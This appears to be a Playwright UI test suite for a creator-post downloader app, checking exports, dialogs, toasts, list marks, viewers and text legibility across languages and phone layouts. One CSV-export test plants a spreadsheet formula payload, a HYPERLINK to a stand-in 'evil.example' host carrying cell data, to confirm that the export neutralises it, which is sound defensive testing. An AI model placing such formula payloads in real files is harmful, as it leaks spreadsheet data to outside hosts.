/**
 * What a second look at every page found: exports, marks, banners, viewers and
 * words that are cut or too small.
 */
import { test, expect, type Page } from './test';
import { answer, calls, emit, inApp, late, menu, pick, usual } from './demo';
import { saved } from './pages';

test.use({ viewport: { width: 1240, height: 800 } });

const CREATOR = 'https://pawchive.pw/patreon/user/48151623';
const POST = `${CREATOR}/post/175580208`;

interface Start {
  lang?: string;
  layout?: string;
  platform?: string;
  hash?: string;
  settings?: object;
  answers?: Parameters<typeof answer>[1];
}

/** Opens the app with a language, layout, settings and answers of the core. */
async function start(page: Page, o: Start = {}) {
  const q = new URLSearchParams({ layout: o.layout ?? 'standard' });
  if (o.lang) q.set('lang', o.lang);
  if (o.platform) q.set('platform', o.platform);
  if (o.settings) await answer(page, { get_settings: { patch: o.settings } });
  if (o.answers) await answer(page, o.answers);
  await page.goto(`/?${q}${o.hash ? `#${o.hash}` : ''}`);
  await expect(page.locator('html[data-ready="1"]')).toHaveCount(1);
}

async function openLink(page: Page, url: string) {
  await page.locator('.linkbar input').fill(url);
  await page.locator('.linkbar input').press('Enter');
}

const phone = { platform: 'android', answers: { storage_access: { value: true } } };
const toasts = (page: Page) => page.locator('.toast');

const job = (id: string, status: string, failed: number) => ({
  id,
  title: `Job ${id}`,
  subtitle: 'x',
  creator: null,
  status,
  mode: 'individual',
  createdAt: 1,
  startedAt: 1,
  finishedAt: null,
  postCount: 1,
  stats: {
    total: 10,
    done: 2,
    failed,
    skipped: 0,
    cancelled: 0,
    active: status === 'running' ? 2 : 0,
    bytes: 1,
    totalBytes: 10,
    partial: 0,
  },
  scan: null,
  error: null,
  speed: status === 'running' ? 1000 : 0,
  current: [],
  folder: 'C:/a',
});
const px = (page: Page, sel: string) =>
  page
    .locator(sel)
    .evaluateAll((els) =>
      els
        .filter((e) => e.checkVisibility())
        .map(
          (e) =>
            `${e.textContent!.trim()}=${parseFloat(getComputedStyle(e).fontSize).toFixed(1)}px`,
        ),
    );

test('German: the two words of the item filter can be read', async ({ page }) => {
  await start(page, { lang: 'de', hash: 'downloads' });
  await page.locator('.details-toggle > button').last().click();
  await page.waitForTimeout(700);
  const bar = page.locator('.item-tools .segmented');
  await bar.scrollIntoViewIfNeeded();
  const sizes = await px(page, '.item-tools .segmented [data-fit]');
  for (const s of sizes) expect(parseFloat(s.split('=')[1]!)).toBeGreaterThanOrEqual(10);
});

test('"forget files" is unticked again after Cancel', async ({ page }) => {
  await start(page, { hash: 'history' });
  await page.getByRole('button', { name: 'Clear history' }).click();
  const dialog = page.getByRole('dialog');
  await dialog.getByRole('checkbox').click();
  await expect(dialog.getByRole('checkbox')).toBeChecked();
  await dialog.getByRole('button', { name: 'Cancel' }).click();
  await expect(dialog).toHaveCount(0);
  await page.getByRole('button', { name: 'Clear history' }).click();
  await expect(dialog.getByRole('checkbox')).not.toBeChecked();
});

test('a failed browser pairing is said', async ({ page }) => {
  await start(page, { hash: 'settings', settings: { bridgeEnabled: true } });
  await answer(page, { bridge_pair: { fail: 'the bridge is not running' } });
  await page.getByRole('button', { name: /Pair/ }).click();
  await page.waitForTimeout(1500);
  await expect(toasts(page).filter({ hasText: 'not running' })).toBeVisible();
  // So is one that cannot be ended.
  await usual(page, 'bridge_pair');
  await page.getByRole('button', { name: /Pair/ }).click();
  await answer(page, { bridge_cancel_pairing: { fail: 'database is locked' } });
  await page.locator('#s-bridge').getByRole('button', { name: 'Cancel' }).click();
  await expect(toasts(page).filter({ hasText: 'database is locked' })).toBeVisible();
});

test('the shut-down countdown and its Cancel are on screen when scrolled down', async ({
  page,
}) => {
  await start(page, { hash: 'downloads' });
  await page.locator('main').evaluate((m) => (m.scrollTop = m.scrollHeight));
  await emit(page, 'queue', {
    hold: null,
    whenDone: 'shutdown',
    actionAt: Date.now() + 60_000,
    awake: false,
    downSites: [],
  });
  await page.waitForTimeout(600);
  await expect(page.getByRole('alert')).toBeInViewport();
});

for (const [name, hash, button] of [
  ['history CSV', 'history', 'CSV'],
  ['watchlist export', 'watchlist', 'Export'],
  ['log save', 'logs', 'Save'],
  ['settings export', 'settings', 'Export'],
] as const) {
  test(`${name}: a file that cannot be written is said`, async ({ page }) => {
    await inApp(page);
    await page.addInitScript(() => {
      const i = (
        window as never as {
          __TAURI_INTERNALS__: { invoke: (c: string, a: unknown) => Promise<unknown> };
        }
      ).__TAURI_INTERNALS__;
      const real = i.invoke;
      i.invoke = (c, a) =>
        c === 'plugin:dialog|save' ? Promise.resolve('Z:/gone/file') : real(c, a);
    });
    await answer(page, { write_text_file: { fail: 'the disk is full' } });
    await page.goto(`/?layout=standard#${hash}`);
    await page.getByRole('button', { name: button, exact: true }).click();
    await expect.poll(async () => (await calls(page, 'write_text_file')).length).toBe(1);
    await page.waitForTimeout(800);
    await expect(toasts(page)).not.toHaveCount(0);
  });
}

test('a video that cannot play shows the message alone', async ({ page }) => {
  await start(page, { hash: 'library' });
  // A real, broken video: the demo's videos have no source at all.
  const gallery = await page.evaluate(async () => {
    const m = await import('/src/lib/mock.ts' as string);
    const g = await m.createMockBackend().invoke('library_media');
    for (const p of g.posts)
      for (const f of p.files)
        if (f.kind === 'video')
          f.demo = { src: 'data:video/mp4;base64,AAAAIGZ0eXBpc29t', thumb: '' };
    return g;
  });
  await answer(page, { library_media: { value: gallery } });
  await page.getByRole('button', { name: 'Refresh' }).click();
  await page.waitForTimeout(600);
  await page.locator('.tile.video').first().click();
  await expect(page.locator('.state.failed')).toBeVisible();
  await page.waitForTimeout(600);
  const video = page.locator('.viewer video');
  await expect(video).toHaveCSS('opacity', '0');
  await expect(video).not.toHaveAttribute('controls');
});

test('History and Downloads say the same of a download with some failed files', async ({
  page,
}) => {
  await start(page, { hash: 'history' });
  const row = page.locator('article.row.bad').first();
  await expect(row).toContainText('2 failed');
  await expect(row.locator('.status')).toHaveText('Completed with errors');
});

test('a creator unwatched on the Watchlist is not still "Watching" in Browse', async ({ page }) => {
  await start(page, {});
  await openLink(page, CREATOR);
  await expect(page.getByRole('button', { name: 'Watching' })).toBeVisible();
  await menu(page, 'watchlist');
  const card = page.locator('article.card', { hasText: 'Aster Vale' });
  await card.hover();
  await card.getByRole('button', { name: 'Remove' }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Remove' }).click();
  await expect(card).toHaveCount(0);
  await menu(page, 'browse');
  await page.waitForTimeout(800);
  await expect(page.getByRole('button', { name: 'Watching' })).toHaveCount(0);
});

test('a favorite removed on Favorites is not still starred in Browse', async ({ page }) => {
  await start(page, {});
  await openLink(page, CREATOR);
  await expect(
    page.locator('.hero').getByRole('button', { name: 'Remove from favorites' }),
  ).toBeVisible();
  await menu(page, 'favorites');
  const row = page.locator('article.row', { hasText: 'Aster Vale' });
  await row.hover();
  await row.getByRole('button', { name: 'Remove' }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Remove' }).click();
  await expect(row).toHaveCount(0);
  await menu(page, 'browse');
  await page.waitForTimeout(800);
  await expect(
    page.locator('.hero').getByRole('button', { name: 'Remove from favorites' }),
  ).toHaveCount(0);
});

test('what the browser extension changes shows in Browse at once', async ({ page }) => {
  await start(page, {});
  await openLink(page, CREATOR);
  const watching = page.getByRole('button', { name: 'Watching' });
  const starred = page.locator('.hero').getByRole('button', { name: 'Remove from favorites' });
  await expect(watching).toBeVisible();
  await expect(starred).toBeVisible();
  await answer(page, { list_watch: { value: [] }, list_favorites: { value: [] } });
  await emit(page, 'lists', null);
  await expect(watching).toHaveCount(0);
  await expect(starred).toHaveCount(0);
  // Changed while another page is open, it shows on the way back.
  await menu(page, 'history');
  await usual(page, 'list_watch', 'list_favorites');
  await emit(page, 'lists', null);
  await menu(page, 'browse');
  await expect(watching).toBeVisible();
  await expect(starred).toBeVisible();
});

test('the marks in Browse stay as they were when nothing can be read', async ({ page }) => {
  await start(page, {});
  await openLink(page, CREATOR);
  const watching = page.getByRole('button', { name: 'Watching' });
  await expect(watching).toBeVisible();
  await menu(page, 'history');
  await answer(page, { list_favorites: { fail: 'database is locked' } });
  await menu(page, 'browse');
  await expect.poll(async () => (await calls(page, 'list_favorites')).length).toBe(1);
  await expect(watching).toBeVisible();
  // A creator or post that did not load has none.
  for (const [url, command] of [
    [CREATOR, 'get_creator'],
    [POST, 'get_post'],
  ] as const) {
    await start(page, {
      answers: { [command]: { fail: 'timed out' }, list_favorites: { value: [] } },
    });
    await openLink(page, url);
    await expect(page.getByText('took too long').first()).toBeVisible();
    await menu(page, 'history');
    await menu(page, 'browse');
    await expect.poll(async () => (await calls(page, 'list_favorites')).length).toBe(1);
    // (What the lists say arrives a moment later.)
    await page.waitForTimeout(300);
    await expect(page.getByText('took too long').first()).toBeVisible();
  }
});

test('the picks for a PDF fit a Library that changed meanwhile', async ({ page }) => {
  // A Library that cannot be read has no picks to keep.
  await start(page, { hash: 'tools/pdf', answers: { library_media: { fail: 'timed out' } } });
  await expect(page.getByText('took too long').first()).toBeVisible();
  await menu(page, 'history');
  await usual(page, 'library_media');

  await page.evaluate(() => (location.hash = 'tools/pdf'));
  await expect(page.getByText('2 of 2 posts')).toBeVisible();
  await page.locator('.posts .post').first().getByRole('checkbox').click();
  await expect(page.getByText('1 of 2 posts')).toBeVisible();
  await menu(page, 'history');
  const gallery = await page.evaluate(async () => {
    const m = await import('/src/lib/mock.ts' as string);
    const g = await m.createMockBackend().invoke('library_media');
    const [post] = g.posts;
    post.files.push({ ...post.files[0], hash: 'f'.repeat(64), path: '/new.png', name: 'new.png' });
    g.posts.push({ ...post, key: 'patreon:48151623:9', postId: '9', title: 'Just saved' });
    return g;
  });
  await answer(page, { library_media: { value: gallery } });
  await page.evaluate(() => (location.hash = 'tools/pdf'));
  await expect(page.getByText('2 of 3 posts')).toBeVisible();
});

test('the History header follows a removed entry', async ({ page }) => {
  await start(page, { hash: 'history' });
  await expect(page.getByText('8 Downloads')).toBeVisible();
  // The core would now count seven.
  await answer(page, {
    library_counts: { value: { files: 1342, posts: 187, history: 7, watch: 2, favorites: 2 } },
  });
  const row = page.locator('article.row').first();
  await row.hover();
  await row.getByRole('button', { name: 'Remove' }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Remove' }).click();
  await expect(page.locator('article.row')).toHaveCount(7);
  await page.waitForTimeout(600);
  await expect(page.getByText('7 Downloads')).toBeVisible();
});

test('a failed update check is in the app language', async ({ page }) => {
  await start(page, { lang: 'de', hash: 'about' });
  await answer(page, {
    check_updates: {
      value: {
        current: '2.5.0',
        latest: null,
        available: false,
        url: 'x',
        sourceUrl: 'x',
        error: 'could not connect',
      },
    },
  });
  await page.locator('section.update button').click();
  await page.waitForTimeout(800);
  await expect(page.locator('section.update')).not.toContainText('could not connect');
});

test('a backup that is too large is not called "not a backup"', async ({ page }) => {
  await start(page, { hash: 'settings' });
  await pick(page, 'C:/x/backup.json');
  await answer(page, { import_backup: { fail: 'too-large' } });
  const restore = async () => {
    await page.getByRole('button', { name: 'Restore', exact: true }).click();
    await page.getByRole('dialog').getByRole('button', { name: 'Restore' }).click();
  };
  await restore();
  await page.waitForTimeout(700);
  await expect(page.locator('.toast')).toContainText('too big to restore');
  await answer(page, { import_backup: { fail: 'the disk is full' } });
  await restore();
  await expect(toasts(page).filter({ hasText: 'The disk is full' })).toBeVisible();
});

test('a CSV cell from the site is not run as a formula', async ({ page }) => {
  await start(page, { hash: 'history' });
  await answer(page, {
    list_history: {
      value: [
        {
          id: 'x',
          title: '=HYPERLINK("http://evil.example/?"&A1,"open me")',
          subtitle: '',
          creator: { service: 'patreon', id: '1', name: '@SUM(1+1)' },
          mode: 'individual',
          status: 'done',
          createdAt: 0,
          startedAt: 0,
          finishedAt: 1_700_000_000_000,
          postCount: 1,
          files: { done: 1, failed: 0, skipped: 0 },
          bytes: 1,
          folder: 'C:/a',
          firstFile: null,
          refs: [],
          errors: [],
        },
      ],
    },
  });
  await page.reload();
  await expect(page.locator('article.row')).toHaveCount(1);
  await page.waitForTimeout(500);
  const file = await saved(page, () =>
    page.getByRole('button', { name: 'CSV', exact: true }).click(),
  );
  expect(file.text).not.toMatch(/(^|,)"?[=@]/m);
});

test('the CSV opens in Excel with its Japanese and Russian titles (UTF-8 mark)', async ({
  page,
}) => {
  await start(page, { hash: 'history' });
  const file = await saved(page, () =>
    page.getByRole('button', { name: 'CSV', exact: true }).click(),
  );
  expect(file.text.charCodeAt(0)).toBe(0xfeff);
});

test('creators found in one folder are not shown for another', async ({ page }) => {
  await start(page, { hash: 'tools' });
  const give = await late(page, 'organize_find', {
    value: {
      source: 'D:/old',
      target: 'x',
      files: 1,
      creators: [{ service: 'patreon', id: '1', name: 'FromOldFolder', files: 1, recorded: false }],
      unmatched: [],
    },
  });
  await pick(page, 'D:/old');
  await page.getByRole('button', { name: 'Change', exact: true }).click();
  await page.getByRole('button', { name: 'Find creators' }).click();
  await pick(page, 'E:/new');
  await page.getByRole('button', { name: 'Change', exact: true }).click();
  await give();
  await page.waitForTimeout(600);
  await expect(page.getByText('FromOldFolder')).toHaveCount(0);
});

test('the contact address in "Identifies as" can be read', async ({ page }) => {
  await start(page, { hash: 'settings' });
  const ua = page.locator('code.ua');
  await ua.scrollIntoViewIfNeeded();
  const cut = await ua.evaluate((e) => e.scrollWidth > e.clientWidth);
  const tip = await ua.getAttribute('data-tip');
  expect(cut && !tip, `cut=${cut} tip=${tip}`).toBeFalsy();
});

test('Power queue panel: a running download with a failed file can still be paused', async ({
  page,
}) => {
  await start(page, {
    layout: 'power',
    answers: { list_jobs: { value: [job('a', 'running', 1), job('b', 'paused', 1)] } },
  });
  const panel = page.locator('section.queue');
  await expect(panel.locator('.row')).toHaveCount(2);
  await expect(panel.locator('.row').nth(0).getByRole('button', { name: 'Pause' })).toBeVisible();
  await expect(panel.locator('.row').nth(1).getByRole('button', { name: 'Resume' })).toBeVisible();
});

test('export of failed files names each post (a search download has no creator)', async ({
  page,
}) => {
  await start(page, {
    hash: 'downloads',
    answers: {
      list_jobs: { value: [{ ...job('s', 'failed', 1), title: '"fog"', finishedAt: 2 }] },
      job_items: {
        value: [
          {
            id: '1',
            kind: 'file',
            label: 'a.png',
            path: 'a',
            target: null,
            status: 'failed',
            bytes: 0,
            totalBytes: 0,
            attempts: 1,
            error: 'HTTP 404',
            skipReason: null,
            fallback: false,
            building: false,
            service: 'patreon',
            creatorId: '48151623',
            postId: '175580208',
          },
        ],
      },
    },
  });
  const file = await saved(page, () => page.getByRole('button', { name: 'Export failed' }).click());
  expect(file.text).toContain('https://');
});

test('recent posts: keep the typed search when the site is switched', async ({ page }) => {
  await start(page, {});
  await page.locator('.ways button').filter({ hasText: 'Recent posts' }).click();
  const box = page.getByRole('textbox', { name: 'Search all posts' });
  await box.fill('harbor');
  await page
    .getByRole('radio', { name: 'Kemono' })
    .or(page.getByRole('button', { name: 'Kemono', exact: true }))
    .first()
    .click();
  await page.waitForTimeout(500);
  await expect(box).toHaveValue('harbor');
});

test('the tooltip of the last month stays in the window', async ({ page }) => {
  await start(page, { hash: 'stats' });
  await page.locator('.col').last().hover();
  const tip = (await page.locator('.tip').boundingBox())!;
  expect(tip.x + tip.width).toBeLessThanOrEqual(1240);
});

for (const lang of ['de', 'es', 'fil', 'fr', 'id', 'it', 'ja', 'pt_BR', 'ru', 'th', 'vi']) {
  test(`phone ${lang}: the words under the tab icons can be read`, async ({ page }) => {
    await page.setViewportSize({ width: 360, height: 740 });
    await start(page, { lang, ...phone });
    await page.waitForTimeout(900);
    const sizes = await px(page, 'nav [data-fit]');
    await expect(page.locator('nav.tabs > *')).toHaveCount(5);
    for (const tab of await page.locator('nav.tabs > *').all())
      await expect(tab).toBeInViewport({ ratio: 1 });
    // (Phones have a narrow font; that of a bare Linux is wide.)
    expect(Math.min(...sizes.map((s) => parseFloat(s.split('=')[1]!)))).toBeGreaterThanOrEqual(8.5);
  });
}

test('phone ru: the four log levels are whole and readable', async ({ page }) => {
  await page.setViewportSize({ width: 360, height: 740 });
  await start(page, {
    lang: 'ru',
    platform: 'android',
    hash: 'settings',
    answers: { storage_access: { value: true } },
  });
  await page.waitForTimeout(600);
  const bar = page.getByRole('radiogroup').filter({ hasText: 'Отладка' });
  await bar.scrollIntoViewIfNeeded();
  await page.waitForTimeout(500);
  const cut = await bar
    .locator('[data-fit]')
    .evaluateAll((els) =>
      els.filter((e) => e.scrollWidth > e.clientWidth).map((e) => e.textContent),
    );
  expect(cut).toEqual([]);
});

test('phone de: the preview badge of a post row is whole', async ({ page }) => {
  await page.setViewportSize({ width: 360, height: 740 });
  await start(page, { lang: 'de', ...phone });
  await openLink(page, CREATOR);
  await page.waitForTimeout(1500);
  const badge = page.locator('.small-only').filter({ hasText: 'Vorschau' }).first();
  expect(await badge.evaluate((e) => e.scrollWidth <= e.clientWidth)).toBe(true);
});

test('a zoomed, moved picture is still on screen after the window gets smaller', async ({
  page,
}) => {
  await start(page, {});
  await openLink(page, POST);
  await page
    .locator('.post .grid button[aria-label]')
    .first()
    .click()
    .catch(() => {});
  if (!(await page.locator('.lightbox').count()))
    await page.locator('.post .grid [role="option"]').first().locator('button').first().click();
  await expect(page.locator('.lightbox .bar')).toBeVisible();
  await page.waitForTimeout(500);
  // Three presses (274 %), dragged to a corner.
  for (let i = 0; i < 3; i++) await page.keyboard.press('+');
  await page.waitForTimeout(300);
  const stage = (await page.locator('.lightbox .zoom').boundingBox())!;
  await page.mouse.move(stage.x + stage.width / 2, stage.y + stage.height / 2);
  await page.mouse.down();
  await page.mouse.move(5000, 5000, { steps: 5 });
  await page.mouse.up();
  await page.setViewportSize({ width: 620, height: 460 });
  await page.waitForTimeout(700);
  const box = (await page.locator('.lightbox .zoom').boundingBox())!;
  const img = (await page.locator('.lightbox .zoom img').boundingBox())!;
  const w = Math.min(box.x + box.width, img.x + img.width) - Math.max(box.x, img.x);
  const h = Math.min(box.y + box.height, img.y + img.height) - Math.max(box.y, img.y);
  expect((Math.max(0, w) * Math.max(0, h)) / (box.width * box.height)).toBeGreaterThan(0.5);
});
